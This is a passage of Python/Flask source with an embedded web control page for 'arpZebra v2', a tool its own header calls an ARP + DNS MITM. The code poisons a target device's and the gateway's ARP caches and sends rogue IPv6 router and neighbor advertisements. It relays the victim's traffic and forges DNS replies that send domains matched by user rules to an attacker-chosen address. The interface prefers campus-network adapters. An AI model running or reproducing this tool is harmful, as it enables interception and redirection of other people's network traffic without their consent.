        if t in (S["gateway"], S["myip"]):
            return False, "目标不能是网关/本机"
        tgt_mac = resolve_mac(S["npf"], t, tries=2, timeout=2)
        if not tgt_mac:
            return False, "目标 %s 无 ARP 响应" % t
        if gw_mac and tgt_mac.lower() == gw_mac.lower():
            return False, "目标返回网关 MAC（离线或代答）"
        if S.get("mymac") and tgt_mac.lower() == S["mymac"].lower():
            return False, "目标 MAC 解析成了本机（IPv4 伪造包干扰），请重试"
        tgt_ip = t
        tgt_mac = tgt_mac.lower()
        tgt_ll, tgt_guas = _v6_lookup_target_addrs(tgt_mac)

    with LK:
        _V6.update({
            "running": True, "stop": False,
            "my_ll": my_ll, "gw_ll": gw_ll, "gw_mac": gw_mac,
            "target": tgt_ip, "target_mac": tgt_mac, "target_ll": tgt_ll,
            "my_gua": _v6_get_my_gua(),
            "ra": 0, "na_gw": 0, "up": 0, "down": 0, "fwd_up": 0, "fwd_down": 0,
            "learned": set(tgt_guas),
            "seen": 0, "seen_notme": 0, "other_src": [],
            "err": "", "start_ts": time.time(),
        })

    threading.Thread(target=_v6_ra_loop, daemon=True).start()
    threading.Thread(target=_v6_na_gw_loop, daemon=True).start()
    threading.Thread(target=_v6_sniff_loop, daemon=True).start()
    return True, ""


def _v6_stop(fast=False):
    """停止 IPv6 NDP 欺骗并尽力恢复。
    fast=True：控制台被直接关闭时用（系统只给约 5 秒），去掉全部等待"""
    _V6["stop"] = True
    if not fast:
        time.sleep(1.0)
    with LK:
        _V6["running"] = False
    # 1. routerlifetime=0 RA：撤销假路由器
    try:
        from scapy.all import (Ether, IPv6, ICMPv6ND_RA, sendp)
        if _V6["my_ll"] and S["npf"]:
            for _ in range(2 if fast else 3):
                bye = (Ether(src=S["mymac"], dst="33:33:00:00:00:01") /
                       IPv6(src=_V6["my_ll"], dst="ff02::1", hlim=255) /
                       ICMPv6ND_RA(chlim=64, routerlifetime=0))
                sendp(bye, iface=S["npf"], verbose=0)
                if not fast:
                    time.sleep(0.2)
    except Exception:
        pass
    # 2. 纠正 NA：把网关里被改成我们的目标地址改回目标真实 MAC
    try:
        from scapy.all import (Ether, IPv6, ICMPv6ND_NA,
                               ICMPv6NDOptDstLLAddr, sendp)
        if _V6.get("gw_mac") and _V6.get("gw_ll") and _V6.get("target_mac"):
            with LK:
                addrs = list(_V6["learned"])[:20]
            for addr in addrs:
                fix = (Ether(src=S["mymac"], dst=_V6["gw_mac"]) /
                       IPv6(src=addr, dst=_V6["gw_ll"], hlim=255) /
                       ICMPv6ND_NA(tgt=addr, R=0, S=0, O=1) /
                       ICMPv6NDOptDstLLAddr(lladdr=_V6["target_mac"]))
                sendp(fix, iface=S["npf"], verbose=0)
    except Exception:
        pass
    return True


@app.route("/api/v6/start", methods=["POST"])
def api_v6_start():
    try:
        d = request.get_json(force=True) or {}
        okk, errmsg = _v6_start(target=d.get("target"))
        if not okk:
            return err(errmsg, 400)
        return ok(my_ll=_V6["my_ll"], gw_ll=_V6["gw_ll"], gw_mac=_V6["gw_mac"],
                  target=_V6.get("target"), target_ll=_V6.get("target_ll"),
                  my_gua=_V6.get("my_gua"))
    except Exception as e:
        return err("v6 start: " + str(e), 500)


@app.route("/api/v6/stop", methods=["POST"])
def api_v6_stop():
    try:
        _v6_stop()
        return ok()
    except Exception as e:
        return err("v6 stop: " + str(e), 500)


@app.route("/api/v6/status")
def api_v6_status():
    with LK:
        return jsonify({
            "ok": True,
            "running": _V6["running"],
            "my_ll": _V6["my_ll"],
            "gw_ll": _V6["gw_ll"],
            "gw_mac": _V6["gw_mac"],
            "ra": _V6["ra"],
            "up": _V6["up"],
            "down": _V6["down"],
            "fwd_up": _V6["fwd_up"],
            "fwd_down": _V6["fwd_down"],
            "learned": len(_V6["learned"]),
            "learned_addrs": list(_V6["learned"])[:10],
            "target": _V6.get("target"),
            "target_mac": _V6.get("target_mac"),
            "target_ll": _V6.get("target_ll"),
            "na_gw": _V6.get("na_gw", 0),
            "my_gua": _V6.get("my_gua"),
            "seen": _V6.get("seen", 0),
            "seen_notme": _V6.get("seen_notme", 0),
            "other_src": _V6.get("other_src", [])[:5],
            "mymac": S.get("mymac"),
            "err": _V6["err"],
            "elapsed": int(time.time() - _V6["start_ts"]) if _V6["start_ts"] and _V6["running"] else 0,
        })


# ---------- 欺骗 ----------

def spoof_loop():
    while S["running"]:
        try:
            p1 = Ether(dst=S["target_mac"]) / ARP(
                op=2, psrc=S["gateway"], hwsrc=S["mymac"],
                pdst=S["target"], hwdst=S["target_mac"])
            p2 = Ether(dst=S["gw_mac"]) / ARP(
                op=2, psrc=S["target"], hwsrc=S["mymac"],
                pdst=S["gateway"], hwdst=S["gw_mac"])
            sendp([p1, p2], iface=S["npf"], verbose=0)
            with LK:
                S["arp_tx"] += 2
        except Exception as e:
            with LK:
                S["err"] = f"spoof: {str(e)[:60]}"
        time.sleep(1.5)


def _extract_host(url):
    """从 URL 提取 hostname（去协议/路径/端口）"""
    if not url:
        return ""
    s = str(url).strip()
    s = re.sub(r"^[a-zA-Z][a-zA-Z0-9+.-]*://", "", s)   # 去协议
    s = s.split("/")[0]                                  # 去路径
    s = s.split("?")[0].split("#")[0]
    if "@" in s:
        s = s.split("@")[-1]
    s = s.split(":")[0]                                  # 去端口
    return s.strip().lower()


def _is_redirect_target(qname):
    """判断域名是否是 302 跳转的目标（含子域）"""
    tgt = _extract_host(_HTTPD.get("redirect", ""))
    if not tgt:
        return False
    q = (qname or "").lower().rstrip(".")
    return q == tgt or q.endswith("." + tgt)


def dns_match(q):
    # 【关键】302 跳转目标永远放行，避免死循环
    if _is_redirect_target(q):
        return None
    for rx, addr, pat in S["dns_rules"]:
        if rx.search(q):
            return addr
    return None


_QNAME_BAD = set('<>"\'`\\{};$|')


def sanitize_qname(qn):
    """DNS 域名是对端可控的任意字节：只留可打印 ASCII（防 XSS / 日志污染）"""
    if not qn:
        return ""
    return "".join(
        ch if (32 <= ord(ch) < 127 and ch not in _QNAME_BAD) else "?"
        for ch in qn)


_IP_RE = re.compile(r"^\d{1,3}(\.\d{1,3}){3}$")
_DNS_CACHE = {}


def valid_ipv4(s):
    return bool(s) and bool(_IP_RE.match(s))


def resolve_target_ip(target):
    """把 address 值解析成 IPv4：已经是 IP 就用，是域名就解析成 IP"""
    t = (target or "").strip()
    if not t:
        return None
    if _IP_RE.match(t):
        return t
    now = time.time()
    c = _DNS_CACHE.get(t)
    if c and (now - c[1]) < 300:
        return c[0]
    try:
        import socket
        ip = socket.gethostbyname(t)
        _DNS_CACHE[t] = (ip, now)
        return ip
    except Exception:
        return None


def dns_reply(pkt, qn, fake):
    try:
        # 支持 address 写域名：自动解析成 IPv4
        ip = resolve_target_ip(fake)
        if not ip:
            return
        resp = (Ether(src=pkt[Ether].dst, dst=pkt[Ether].src) /
                IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1, qd=pkt[DNS].qd,
                    an=DNSRR(rrname=qn, type="A", ttl=30, rdata=ip)))
        sendp(resp, iface=S["npf"], verbose=0)
        with LK:
            S["dns_spoofed"] += 1
    except Exception:
        pass


def _v6_dns_reply(pkt, fake):
    """伪造 IPv6 DNS 应答：A 查询回劫持服务器 IPv4；
    AAAA 回本机 GUA（没有 GUA 时回 NODATA，目标回落 IPv4 走 A 劫持）"""
    try:
        from scapy.all import (Ether, IPv6, UDP, DNS, DNSRR, sendp)
        qd = pkt[DNS].qd
        qtype = int(qd.qtype)
        if qtype == 1:
            ip = resolve_target_ip(fake)
            if not ip:
                return
            an = DNSRR(rrname=qd.qname, type="A", ttl=30, rdata=ip)
        elif qtype == 28:
            gua = _V6.get("my_gua")
            if gua:
                an = DNSRR(rrname=qd.qname, type="AAAA", ttl=30, rdata=gua)
            else:
                an = None          # NODATA：目标回落 IPv4（那里有 A 劫持）
        else:
            return
        resp = (Ether(src=pkt[Ether].dst, dst=pkt[Ether].src) /
                IPv6(src=pkt[IPv6].dst, dst=pkt[IPv6].src, hlim=255) /
                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1, qd=qd, an=an))
        sendp(resp, iface=S["npf"], verbose=0)
        with LK:
            S["dns_spoofed"] += 1
    except Exception:
        pass


def sniff_loop():
    def handle(pkt):
        if not S["running"]:
            return
        try:
            if Ether not in pkt or IP not in pkt:
                return
            if pkt[Ether].dst.lower() != S["mymac"].lower():
                return
            sz = len(pkt)
            srcn, dstn = pkt[IP].src, pkt[IP].dst
            with LK:
                S["rx"] += 1
                S["flow"].append((time.time(), sz))
                if len(S["flow"]) > 3000:
                    S["flow"] = S["flow"][-3000:]
                if srcn == S["target"]:
                    S["bytes_out"] += sz
                else:
                    S["bytes_in"] += sz

            if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                try:
                    qn = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                except Exception:
                    qn = ""
                qn = sanitize_qname(qn)
                if qn:
                    with LK:
                        S["dns_log"].append({"t": time.strftime("%H:%M:%S"), "q": qn})
                        if len(S["dns_log"]) > 600:
                            S["dns_log"] = S["dns_log"][-600:]
                    fake = dns_match(qn)
                    if fake:
                        dns_reply(pkt, pkt[DNS].qd.qname, fake)
                        return

            if srcn == S["target"]:
                fw = Ether(src=S["mymac"], dst=S["gw_mac"]) / pkt[IP]
            elif dstn == S["target"]:
                fw = Ether(src=S["mymac"], dst=S["target_mac"]) / pkt[IP]
            else:
                return
            sendp(fw, iface=S["npf"], verbose=0)
            with LK:
                S["fwd"] += 1
        except Exception:
            pass

    try:
        sniff(iface=S["npf"], prn=handle, store=False,
              filter=f"host {S['target']}", timeout=7200)
    except Exception as e:
        with LK:
            S["err"] = f"sniff: {str(e)[:60]}"


def restore_arp(fast=False):
    """把目标和网关的 ARP 表改回真实 MAC。
    fast=True：控制台被直接关闭时用（系统只给约 5 秒），去掉全部等待"""
    if not S["target_mac"] or not S["gw_mac"]:
        return
    try:
        p1 = Ether(dst=S["target_mac"]) / ARP(
            op=2, psrc=S["gateway"], hwsrc=S["gw_mac"],
            pdst=S["target"], hwdst=S["target_mac"])
        p2 = Ether(dst=S["gw_mac"]) / ARP(
            op=2, psrc=S["target"], hwsrc=S["target_mac"],
            pdst=S["gateway"], hwdst=S["gw_mac"])
        for _ in range(3 if fast else 5):
            sendp([p1, p2], iface=S["npf"], verbose=0)
            if not fast:
                time.sleep(0.2)
    except Exception:
        pass


# ---------- API ----------

def ok(**kw):
    d = {"ok": True}
    d.update(kw)
    return jsonify(d)


def err(msg, code=400):
    return jsonify({"ok": False, "error": msg}), code


@app.route("/")
def index():
    return render_template_string(PAGE)


@app.route("/api/ifaces")
def api_ifaces():
    try:
        return ok(ifaces=list_ifaces())
    except Exception as e:
        return err(str(e), 500)


@app.route("/api/select", methods=["POST"])
def api_select():
    try:
        d = request.get_json(force=True) or {}
        S["npf"] = d.get("npf")
        S["desc"] = d.get("desc", "")
        S["mymac"] = d.get("mac", "")
        S["myip"] = d.get("ip", "")
        S["gateway"] = get_gateway() or ""
        S["gw_mac"] = None
        load_devices()      # 加载历史设备（重启后列表不空）
        return ok(my_ip=S["myip"], gateway=S["gateway"], my_mac=S["mymac"])
    except Exception as e:
        return err(f"select: {e}", 500)


@app.route("/api/watch/start", methods=["POST"])
def api_watch_start():
    try:
        if not S["npf"]:
            return err("未选网卡")
        if S["watching"]:
            return ok(msg="已在监听")
        S["_stop_watch"] = False
        S["watching"] = True
        t = threading.Thread(target=watch_loop, daemon=True)
        t.start()
        S["watch_thread"] = t
        return ok()
    except Exception as e:
        return err(f"watch: {e}", 500)


@app.route("/api/watch/stop", methods=["POST"])
def api_watch_stop():
    S["_stop_watch"] = True
    return ok()


@app.route("/api/scan", methods=["POST"])
def api_scan():
    was = False
    try:
        if not S["npf"]:
            return err("未选网卡")
        d = request.get_json(force=True) or {}
        seg = d.get("seg") or ".".join(S["myip"].split(".")[:3]) + ".0/24"
        was = pause_watch()
        if not S["gw_mac"] and S["gateway"]:
            S["gw_mac"] = resolve_mac(S["npf"], S["gateway"])
        gwmac = (S["gw_mac"] or "").lower()

        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=seg),
                      iface=S["npf"], timeout=4, verbose=0)
        real, spoofed = 0, 0
        for _s, r in ans:
            m = r.hwsrc.lower()
            if gwmac and m == gwmac:
                spoofed += 1
                continue
            if add_device(r.psrc, r.hwsrc, "scan"):
                real += 1
            else:
                real += 1
        return ok(scanned=seg, total=len(ans), spoofed=spoofed, found=real)
    except Exception as e:
        return err(f"scan: {e}\n{traceback.format_exc()[:200]}", 500)
    finally:
        resume_watch(was)


@app.route("/api/probe", methods=["POST"])
def api_probe():
    was = False
    try:
        if not S["npf"]:
            return err("未选网卡")
        d = request.get_json(force=True) or {}
        ip = (d.get("ip") or "").strip()
        if not ip:
            return err("请输入 IP")
        if not valid_ipv4(ip):
            return err("IP 格式不对")
        was = pause_watch()
        mac = resolve_mac(S["npf"], ip, tries=3, timeout=2)
        if not mac:
            return err(f"{ip} 无 ARP 响应（离线或不同广播域）", 404)
        gw = (S["gw_mac"] or "").lower()
        is_gw = bool(gw and mac.lower() == gw)
        if not is_gw:
            add_device(ip, mac, "probe")
        return ok(ip=ip, mac=mac, vendor=vendor(mac), is_gateway=is_gw)
    except Exception as e:
        return err(f"probe: {e}", 500)
    finally:
        resume_watch(was)


@app.route("/api/auto/start", methods=["POST"])
def api_auto_start():
    try:
        if not S["npf"]:
            return err("未选网卡")
        okk = start_auto()
        return ok(enabled=_AUTO["enabled"], already=not okk)
    except Exception as e:
        return err(f"auto: {e}", 500)


@app.route("/api/auto/stop", methods=["POST"])
def api_auto_stop():
    try:
        stop_auto()
        return ok(enabled=False)
    except Exception as e:
        return err(f"auto: {e}", 500)


@app.route("/api/auto/status")
def api_auto_status():
    return jsonify({
        "enabled": _AUTO["enabled"],
        "interval": _AUTO["interval"],
        "rounds": _AUTO["rounds"],
        "hits": _AUTO["hits"],
        "last_run": int(_AUTO["last_run"]) if _AUTO["last_run"] else 0,
    })


@app.route("/api/add", methods=["POST"])
def api_add():
    """手动把 IP 加入候选（自动发现会持续探测它）"""
    try:
        d = request.get_json(force=True) or {}
        ip = (d.get("ip") or "").strip()
        if not ip:
            return err("请输入 IP")
        if not re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ip):
            return err("IP 格式不对")
        with LK:
            if ip not in S["devices"]:
                S["devices"][ip] = {"mac": "?", "hits": 0,
                                    "first": time.time(), "last": 0,
                                    "source": "manual"}
        save_devices()
        return ok(ip=ip)
    except Exception as e:
        return err(f"add: {e}", 500)


@app.route("/api/dns", methods=["POST"])
def api_dns():
    try:
        d = request.get_json(force=True) or {}
        text = d.get("text", "")
        rules, cur = [], {}
        for line in text.splitlines():
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            if s.startswith("- "):
                if cur.get("m") and cur.get("a"):
                    try:
                        rules.append([re.compile(cur["m"]), cur["a"], cur["m"]])
                    except re.error:
                        pass
                cur = {}
                s = s[2:].strip()
            if ":" in s:
                k, v = s.split(":", 1)
                k, v = k.strip().lower(), v.strip().strip('"').strip("'")
                if k in ("match", "domain"):
                    cur["m"] = v
                elif k in ("address", "ip"):
                    cur["a"] = v
        if cur.get("m") and cur.get("a"):
            try:
                rules.append([re.compile(cur["m"]), cur["a"], cur["m"]])
            except re.error:
                pass
        S["dns_rules"] = rules
        return ok(count=len(rules))
    except Exception as e:
        return err(f"dns: {e}", 500)


@app.route("/api/start", methods=["POST"])
def api_start():
    try:
        if not S["npf"]:
            return err("未选网卡")
        d = request.get_json(force=True) or {}
        t = (d.get("target") or "").strip()
        if not t:
            return err("未选目标")
        if not valid_ipv4(t):
            return err("IP 格式不对")
        if t == S["gateway"]:
            return err("禁止打网关")
        if t == S["myip"]:
            return err("禁止打本机")
        if t.endswith(".255") or t.endswith(".0"):
            return err("广播/网络地址")

        # 先停监听（释放 Npcap 句柄给 srp）
        if S["watching"]:
            S["_stop_watch"] = True
            S["watching"] = False
            time.sleep(1.2)   # watch_loop sniff timeout=0.8，1.2 秒足够

        tmac = resolve_mac(S["npf"], t, tries=3, timeout=2)
        if not tmac:
            return err(f"目标 {t} 无 ARP 响应", 404)
        gwmac = S["gw_mac"] or resolve_mac(S["npf"], S["gateway"], tries=3, timeout=2)
        if not gwmac:
            return err(f"网关 {S['gateway']} 无响应", 500)
        if gwmac.lower() == tmac.lower():
            return err(f"目标 {t} 返回网关 MAC（离线或代答）", 400)
        if S["mymac"] and tmac.lower() == S["mymac"].lower():
            return err("目标 MAC 解析成了本机（伪造包干扰），请重试", 400)

        S["gw_mac"] = gwmac
        S["target"] = t
        S["target_mac"] = tmac
        S["arp_tx"] = S["rx"] = S["fwd"] = 0
        S["bytes_in"] = S["bytes_out"] = 0
        S["dns_spoofed"] = 0
        S["dns_log"] = []
        S["flow"] = []
        S["start_ts"] = time.time()
        S["err"] = ""
        S["running"] = True

        threading.Thread(target=spoof_loop, daemon=True).start()
        threading.Thread(target=sniff_loop, daemon=True).start()
        return ok(target=t, target_mac=tmac, gateway_mac=gwmac)
    except Exception as e:
        return err(f"start: {e}\n{traceback.format_exc()[:300]}", 500)


@app.route("/api/stop", methods=["POST"])
def api_stop():
    try:
        S["running"] = False
        time.sleep(0.2)
        restore_arp()
        return ok()
    except Exception as e:
        return err(f"stop: {e}", 500)


@app.route("/api/stats")
def api_stats():
    try:
        now = time.time()
        buckets = [0] * 40
        with LK:
            for ts, sz in S["flow"]:
                idx = int(now - ts)
                if 0 <= idx < 40:
                    buckets[39 - idx] += sz
            devs = []
            for ip, d in S["devices"].items():
                devs.append({
                    "ip": ip, "mac": d["mac"], "vendor": vendor(d["mac"]),
                    "hits": d["hits"], "source": d["source"],
                    "age": int(now - d["first"]),
                    "idle": int(now - d["last"]),
                })
            devs.sort(key=lambda x: (-x["hits"], x["ip"]))
            return jsonify({
                "ok": True,
                "running": S["running"], "watching": S["watching"],
                "target": S["target"], "target_mac": S["target_mac"],
                "gateway": S["gateway"], "gateway_mac": S["gw_mac"],
                "my_ip": S["myip"], "my_mac": S["mymac"], "iface": S["desc"],
                "arp_tx": S["arp_tx"], "rx": S["rx"], "fwd": S["fwd"],
                "bytes_in": S["bytes_in"], "bytes_out": S["bytes_out"],
                "dns_spoofed": S["dns_spoofed"],
                "dns_log": S["dns_log"][-40:][::-1],
                "dns_rules": [{"pattern": p, "address": a} for _r, a, p in S["dns_rules"]],
                "elapsed": int(now - S["start_ts"]) if S["start_ts"] else 0,
                "flow": buckets, "devices": devs, "err": S["err"],
                "auto": {"enabled": _AUTO["enabled"],
                         "rounds": _AUTO["rounds"],
                         "hits": _AUTO["hits"],
                         "interval": _AUTO["interval"]},
            })
    except Exception as e:
        return err(f"stats: {e}", 500)


# ---------- 前端 ----------

PAGE = r"""
<!DOCTYPE html>
<html lang="zh">
<head>
<meta charset="utf-8">
<title>arpZebra v2</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{--bg:#0a0e14;--panel:#12171f;--bd:#1f2937;--fg:#d1d5db;--dim:#6b7280;
      --gn:#22c55e;--yl:#eab308;--rd:#ef4444;--bl:#3b82f6;--pu:#a855f7;--cy:#06b6d4}
body{background:var(--bg);color:var(--fg);font:13px/1.6 "Consolas",monospace;padding:14px}
h1{font-size:15px;color:var(--gn);letter-spacing:3px;margin-bottom:12px;font-weight:600}
h1 small{color:var(--dim);font-size:11px;letter-spacing:0;margin-left:10px}
.wrap{display:grid;grid-template-columns:380px 1fr;gap:10px}
.card{background:var(--panel);border:1px solid var(--bd);border-radius:8px;padding:12px;margin-bottom:10px}
.card h2{font-size:11px;color:var(--cy);letter-spacing:1.5px;margin-bottom:10px;
  text-transform:uppercase;display:flex;justify-content:space-between;align-items:center}
input,select,textarea,button{background:#0a0e14;color:var(--fg);border:1px solid var(--bd);
  border-radius:5px;padding:6px 9px;font:inherit;font-size:12px;outline:none}
input:focus,select:focus,textarea:focus{border-color:var(--bl)}
select{width:100%}
button{cursor:pointer;transition:.15s;font-weight:500}
button:hover{background:#1a2230;border-color:var(--bl)}
button.pri{background:#166534;border-color:var(--gn);color:#dcfce7}
button.pri:hover{background:#15803d}
button.dan{background:#7f1d1d;border-color:var(--rd);color:#fecaca}
button.dan:hover{background:#991b1b}
button:disabled{opacity:.35;cursor:not-allowed}
.row{display:flex;justify-content:space-between;padding:3px 0;font-size:12px}
.row .k{color:var(--dim)}
table{width:100%;border-collapse:collapse;font-size:11.5px}
th{text-align:left;color:var(--dim);font-weight:normal;padding:5px 4px;
  border-bottom:1px solid var(--bd);font-size:10.5px;text-transform:uppercase}
td{padding:5px 4px;border-bottom:1px solid #151b24}
tr.dev{cursor:pointer}
tr.dev:hover{background:#151d28}
tr.sel{background:#1e3a5f}
tr.me{opacity:.5;cursor:not-allowed}
.big{font-size:20px;font-weight:700;color:var(--gn)}
.mono{font-family:monospace;font-size:11px;color:var(--dim)}
.tag{display:inline-block;padding:1px 5px;border-radius:3px;font-size:9.5px;
  background:#1e3a5f;color:#93c5fd;margin-right:4px}
.tag.gw{background:#422006;color:#fbbf24}
.tag.me{background:#1e3a2f;color:#4ade80}
.tag.w{background:#3b0764;color:#d8b4fe}
.tag.s{background:#0c4a6e;color:#7dd3fc}
.tag.p{background:#422006;color:#fde68a}
canvas{width:100%;height:70px;display:block;margin:6px 0}
#dnsBox{max-height:240px;overflow-y:auto}
#dnsBox div{display:flex;gap:8px;padding:3px 0;border-bottom:1px solid #151b24;font-size:11.5px}
#devBox{max-height:280px;overflow-y:auto}
.stat{display:flex;gap:18px;margin-bottom:10px}
.stat>div{flex:1}
.stat .v{font-size:22px;font-weight:700;line-height:1.1}
.stat .l{font-size:10px;color:var(--dim);text-transform:uppercase;letter-spacing:1px}
.dot{display:inline-block;width:7px;height:7px;border-radius:50%;margin-right:5px}
.dot.on{background:var(--gn);box-shadow:0 0 6px var(--gn)}
.dot.off{background:#374151}
.hit{color:var(--gn)}
.pass{color:var(--dim)}
.errbox{color:var(--rd);font-size:11px;margin-top:6px;word-break:break-all}
</style>
</head>
<body>
<h1>arpZebra <small>ARP + DNS MITM · v2</small></h1>

<div class="wrap">
  <div>
    <div class="card">
      <h2>网卡</h2>
      <select id="ifSel"></select>
      <div class="row"><span class="k">本机 IP</span><span id="myIp">-</span></div>
      <div class="row"><span class="k">网关</span><span id="gwIp">-</span></div>
      <div class="row"><span class="k">本机 MAC</span><span class="mono" id="myMac">-</span></div>
      <div class="row"><span class="k">网关 MAC</span><span class="mono" id="gwMac">-</span></div>
    </div>

    <div class="card">
      <h2>发现设备
        <span id="watchState" style="font-size:10px;color:#6b7280">
          <span class="dot off"></span>未监听</span>
      </h2>
      <div style="display:flex;gap:6px;margin-bottom:8px">
        <button id="watchBtn" style="flex:1">▶ 开始监听</button>
        <button id="scanBtn" style="flex:1">扫描 /24</button>
      </div>
      <div style="display:flex;gap:6px;margin-bottom:8px">
        <input id="manualIp" placeholder="手动输入 IP" style="flex:1">
        <button id="probeBtn">探测</button>
      </div>
      <div id="probeMsg" style="font-size:11px;color:var(--dim);margin-bottom:6px">
        点「开始监听」，让目标设备产生网络活动</div>
      <div id="devBox">
        <table><thead><tr><th>IP</th><th>MAC</th><th>次数</th><th>来源</th></tr></thead>
        <tbody id="devBody"><tr><td colspan="4" style="text-align:center;color:#6b7280">暂无设备</td></tr></tbody></table>
      </div>
    </div>
  </div>

  <div>
    <div class="card">
      <h2>状态</h2>
      <div class="stat">
        <div><div class="v" id="vElapsed">00:00:00</div><div class="l">运行时间</div></div>
        <div><div class="v" id="vRx">0</div><div class="l">捕获包</div></div>
        <div><div class="v" id="vFwd">0</div><div class="l">已转发</div></div>
        <div><div class="v" id="vDns" style="color:var(--pu)">0</div><div class="l">DNS 伪造</div></div>
        <div style="flex:0;display:flex;gap:6px;align-items:center">
          <button class="pri" id="startBtn">▶ 开始</button>
          <button class="dan" id="stopBtn" disabled>■ 停止</button>
        </div>
      </div>
      <canvas id="flow"></canvas>
      <div class="row"><span class="k">目标</span><span id="vTarget">-</span></div>
      <div class="row"><span class="k">目标 MAC</span><span class="mono" id="vTmac">-</span></div>
      <div class="row"><span class="k">流量 出/入</span><span id="vBytes">-</span></div>
      <div class="errbox" id="errBox"></div>
    </div>

    <div class="card">
      <h2>DNS 规则</h2>
      <textarea id="dnsText" rows="6" style="width:100%;font-size:11.5px" placeholder="dns:
  - match: &quot;.*vivo\.com\.cn&quot;
    address: 192.168.1.100
  - match: &quot;.*&quot;
    address: 192.168.1.100"></textarea>
      <div style="margin-top:8px;display:flex;gap:8px;align-items:center">
        <button id="dnsBtn">应用</button>
        <span class="mono" id="dnsCount">0 条</span>
        <span style="color:var(--dim);font-size:11px">匹配的域名会返回伪造 IP</span>
      </div>
    </div>

    <div class="card">
      <h2>实时 DNS</h2>
      <div id="dnsBox"><div style="color:#6b7280">等待...</div></div>
    </div>
  </div>
</div>

<script>
const $=id=>document.getElementById(id);
let selected=null, ifaces=[];

async function api(url,opt){
  const r=await fetch(url,opt||{});
  return await r.json();
}
async function post(url,body){
  return await api(url,{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify(body||{})});
}

async function loadIfaces(){
  const d=await api('/api/ifaces');
  if(!d.ok){ alert('获取网卡失败: '+d.error); return; }
  ifaces=d.ifaces;
  const s=$('ifSel'); s.innerHTML='';
  ifaces.forEach((x,i)=>{
    const o=document.createElement('option');
    o.value=i; o.textContent=x.desc+' ('+x.ip+')';
    s.appendChild(o);
  });
  if(ifaces.length){
    // 自动优先选校园网 / WLAN 网卡
    let idx = ifaces.findIndex(x=>x.ip && x.ip.startsWith('172.20.'));
    if(idx<0) idx = ifaces.findIndex(x=>/Realtek|WiFi|Wireless/i.test(x.desc));
    if(idx<0) idx = 0;
    s.value = idx;
    await doSelect();
  }
}

async function doSelect(){
  const i=parseInt($('ifSel').value)||0;
  const w=ifaces[i];
  const d=await post('/api/select',w);
  if(!d.ok){ alert('选网卡失败: '+d.error); return; }
  $('myIp').textContent=d.my_ip;
  $('gwIp').textContent=d.gateway;
  $('myMac').textContent=d.my_mac;
}

$('ifSel').onchange=doSelect;

$('watchBtn').onclick=async()=>{
  const st=$('watchState').textContent;
  if(st.includes('监听中')){
    await post('/api/watch/stop');
  } else {
    const d=await post('/api/watch/start');
    if(!d.ok){ alert(d.error); }
  }
};

$('scanBtn').onclick=async()=>{
  $('scanBtn').disabled=true; $('scanBtn').textContent='扫描中';
  try{
    const seg=$('manualIp').dataset.seg||'';
    const d=await post('/api/scan',{seg:seg||null});
    if(!d.ok){ $('probeMsg').textContent='扫描失败: '+d.error; return; }
    $('probeMsg').innerHTML=`扫描 ${d.scanned} · 响应 ${d.total} · 代答 ${d.spoofed} · <span style="color:#22c55e">真实 ${d.found}</span>`;
  } finally {
    $('scanBtn').disabled=false; $('scanBtn').textContent='扫描 /24';
  }
};

$('probeBtn').onclick=async()=>{
  const ip=$('manualIp').value.trim();
  if(!ip){ alert('请输入 IP'); return; }
  $('probeBtn').disabled=true; $('probeBtn').textContent='...';
  try{
    const d=await post('/api/probe',{ip});
    if(!d.ok){
      $('probeMsg').innerHTML='<span style="color:#ef4444">'+d.error+'</span>';
      return;
    }
    if(d.is_gateway){
      $('probeMsg').innerHTML=`<span style="color:#eab308">${d.ip} 返回网关 MAC，目标可能离线</span>`;
      return;
    }
    selected=d.ip;
    $('probeMsg').innerHTML=`<span style="color:#22c55e">✓ ${d.ip}</span> <span class="mono">${d.mac}</span> ${d.vendor}<br><span style="color:#22c55e">已设为目标</span>`;
  } finally {
    $('probeBtn').disabled=false; $('probeBtn').textContent='探测';
  }
};

$('dnsBtn').onclick=async()=>{
  const d=await post('/api/dns',{text:$('dnsText').value});
  if(d.ok){ $('dnsCount').textContent=d.count+' 条规则'; }
  else alert(d.error);
};

$('startBtn').onclick=async()=>{
  if(!selected){ alert('请先监听/扫描并点选一个设备'); return; }
  $('startBtn').disabled=true;
  const d=await post('/api/start',{target:selected});
  if(!d.ok){
    alert('启动失败: '+d.error);
    $('startBtn').disabled=false;
    return;
  }
  $('stopBtn').disabled=false;
};

$('stopBtn').onclick=async()=>{
  await post('/api/stop');
  $('stopBtn').disabled=true; $('startBtn').disabled=false;
};

function hms(s){const h=(s/3600|0).toString().padStart(2,'0'),
  m=(s%3600/60|0).toString().padStart(2,'0'),
  x=(s%60).toString().padStart(2,'0');return h+':'+m+':'+x;}
function kb(n){return n>1048576?(n/1048576).toFixed(1)+' MB':(n/1024).toFixed(1)+' KB';}

function drawFlow(a){
  const c=$('flow'),ctx=c.getContext('2d');
  const w=c.width=c.clientWidth,h=c.height=70;
  ctx.clearRect(0,0,w,h);
  const mx=Math.max(1,...a);
  ctx.beginPath();ctx.strokeStyle='#22c55e';ctx.lineWidth=1.5;
  a.forEach((v,i)=>{const x=i/(a.length-1)*w,y=h-(v/mx)*(h-10)-3;
    i?ctx.lineTo(x,y):ctx.moveTo(x,y);});
  ctx.stroke();
  ctx.lineTo(w,h);ctx.lineTo(0,h);ctx.closePath();
  ctx.fillStyle='rgba(34,197,94,.12)';ctx.fill();
}

let lastDev='';
function renderDevices(devs,target){
  const key=JSON.stringify(devs.map(d=>[d.ip,d.mac,d.hits]));
  if(key===lastDev) return;
  lastDev=key;
  const tb=$('devBody');
  if(!devs.length){
    tb.innerHTML='<tr><td colspan="4" style="text-align:center;color:#6b7280">暂无设备（点开始监听）</td></tr>';
    return;
  }
  tb.innerHTML='';
  devs.forEach(d=>{
    const tr=document.createElement('tr');
